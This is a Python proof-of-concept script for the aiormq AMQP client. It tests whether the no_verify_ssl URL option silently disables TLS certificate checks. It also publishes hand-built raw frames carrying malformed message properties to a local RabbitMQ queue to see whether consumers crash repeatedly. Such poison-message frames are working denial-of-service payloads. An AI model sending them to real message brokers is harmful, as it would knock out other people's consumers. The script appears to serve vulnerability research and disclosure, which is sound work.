"""PoC for aiormq. Needs a local RabbitMQ (guest:guest) on 5672.
Part 1 also needs TLS on 5671 with a certificate that the system does not trust."""
import asyncio
import logging
import struct

import aiormq
import pamqp.frame
from aiormq import spec
from aiormq.abc import ChannelFrame

HOST = "guest:guest@localhost"


async def no_verify_ssl():
    for value in ("0", "false", "False", "no", "1"):
        try:
            async with aiormq.connect(f"amqps://{HOST}:5671//?no_verify_ssl={value}"):
                print(f"no_verify_ssl={value}: connected, certificate not verified")
        except Exception as e:
            print(f"no_verify_ssl={value}: refused, {type(e).__name__}")


async def poison(name, flag, payload):
    """Publish one message with a raw content header, then consume it."""
    url = f"amqp://{HOST}//"
    async with aiormq.connect(url) as publisher:
        channel = await publisher.channel()
        queue = (await channel.queue_declare(f"poc-{name}")).queue
        header = struct.pack(">HHQH", 60, 0, 1, flag) + payload
        await publisher.write_queue.put(ChannelFrame(
            pamqp.frame.marshal(spec.Basic.Publish(routing_key=queue), channel.number)
            + struct.pack(">BHI", 2, channel.number, len(header)) + header + b"\xce"
            + struct.pack(">BHI", 3, channel.number, 1) + b"x\xce", False,
        ))
        await asyncio.sleep(0.5)
        for attempt in (1, 2, 3):
            consumer = await aiormq.connect(url)
            received = []

            async def callback(message):
                received.append(message)

            await (await consumer.channel()).basic_consume(queue, callback)
            await asyncio.sleep(0.5)
            print(f"{name}, consumer {attempt}: connection closed={consumer.is_closed}, "
                  f"messages received={len(received)}")
            await consumer.close()
        await asyncio.sleep(0.5)
        count = (await channel.queue_declare(queue, passive=True)).message_count
        print(f"{name}: messages still in the queue={count}")
        await channel.queue_delete(queue)


async def main():
    await no_verify_ssl()
    await poison("message_id is not UTF-8", 1 << 7, b"\x02\xff\xfe")
    await poison("header key is not UTF-8", 1 << 13, struct.pack(">I", 3) + b"\x01\xffV")
    await poison("timestamp out of range", 1 << 6, struct.pack(">Q", 2**63 - 1))


logging.disable(logging.CRITICAL)
asyncio.run(asyncio.wait_for(main(), 60))
